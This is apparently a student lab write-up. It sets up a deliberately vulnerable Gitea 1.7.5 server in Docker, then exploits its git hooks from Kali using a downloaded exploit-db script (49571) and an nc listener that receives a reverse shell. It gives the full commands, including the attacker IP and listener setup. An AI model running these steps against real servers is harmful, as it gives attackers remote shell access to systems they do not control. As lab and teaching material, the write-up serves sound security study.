# Gitea Install 
## Step by Step
* Install Docker on your target server
* Docker install example for RHEL/CentOS
```
curl -fsSL https://get.docker.com/ | sh
systemctl start docker && systemctl enable docker
```
* Install Docker Compose
* Docker Compose install example for RHEL/CentOS
```
curl -L "https://github.com/docker/compose/releases/download/1.29.1/docker-compose-$(uname -s)-$(uname -m)" -o /usr/local/bin/docker-compose
chmod +x /usr/local/bin/docker-compose
ln -s /usr/local/bin/docker-compose /usr/bin/docker-compose
```
* Gitea docker-compose.yml
```

version: "3"

networks:
  gitea:
    external: false

services:
  server:
    image: gitea/gitea:1.7.5
    container_name: gitea
    environment:
      - USER_UID=1000
      - USER_GID=1000
    restart: always
    networks:
      - gitea
    volumes:
      - ./gitea:/data
      - /etc/timezone:/etc/timezone:ro
      - /etc/localtime:/etc/localtime:ro
    ports:
      - "80:3000"
      - "222:22"
```
* Note I chose version 1.7.5 for this exploit but it works for any version between 1.1.0 and 1.12.5
* Run the container with `docker-compose up -d`
* Navigate to the servers IP in a browser to complete setup graphically.
* Initial page should look something like this.
![](https://github.com/colinChamp/SEC440-Final/blob/main/Pictures/GiteaBase.png)
* Click any button to be brought to first time setup
* In setup all variables can remain the same but I suggest changing the site base url to the servers IP
![](https://github.com/colinChamp/SEC440-Final/blob/main/Pictures/GiteaFirstTimeSetup.png)
* After that completes click Register and make a user to be the site Admin
![](https://github.com/colinChamp/SEC440-Final/blob/main/Pictures/GiteaAdminCreation.png)
* Log out of the admin account and go to Register again
* Next create a user to exploit, in our case username: test password: password123
![](https://github.com/colinChamp/SEC440-Final/blob/main/Pictures/TestAccountCreation.png)
* Log out of test and log back in as the site admin
* In the admin's drop down menu there is a tab called Site Administration, click that
![](https://github.com/colinChamp/SEC440-Final/blob/main/Pictures/SiteAdministration.png)
* Navigate to User Accounts and click edit on the test user
![](https://github.com/colinChamp/SEC440-Final/blob/main/Pictures/UserAccounts.png)
* Towards the bottom of the settings there is an option called May Create Git Hooks, make sure that is checked as it allows our exploit to work
![](https://github.com/colinChamp/SEC440-Final/blob/main/Pictures/GitHooksEnabled.png)
* Finally save and exit as setup is done

# Kali Prep and Exploitation
* On your kali box open two terminals
## Terminal 1
* Run `curl -o 49571.py https://www.exploit-db.com/download/49571`
* To see the scripts options run `python3 49571.py -h`
* Setup terminal 2 before running the script
## Terminal 2
* Simply run `nc -lvp 4444` to setup a TCP Listener on port 4444
## Terminal 1 Cont.
* Run `python3 49571.py -v -t http://server_ip -u test -p password123 -I attacker_ip -p 4444`Replacing the server_ip with the gitea host IP and attacker_ip with your Kali box's IP
![](https://github.com/colinChamp/SEC440-Final/blob/main/Pictures/PreExploit.png)
* After the exploit does its magic you should have a bash shell on the `nc` terminal
![](https://github.com/colinChamp/SEC440-Final/blob/main/Pictures/PostExploit.png)
* This bash shell is authenticated as the git user with control over the gitea services

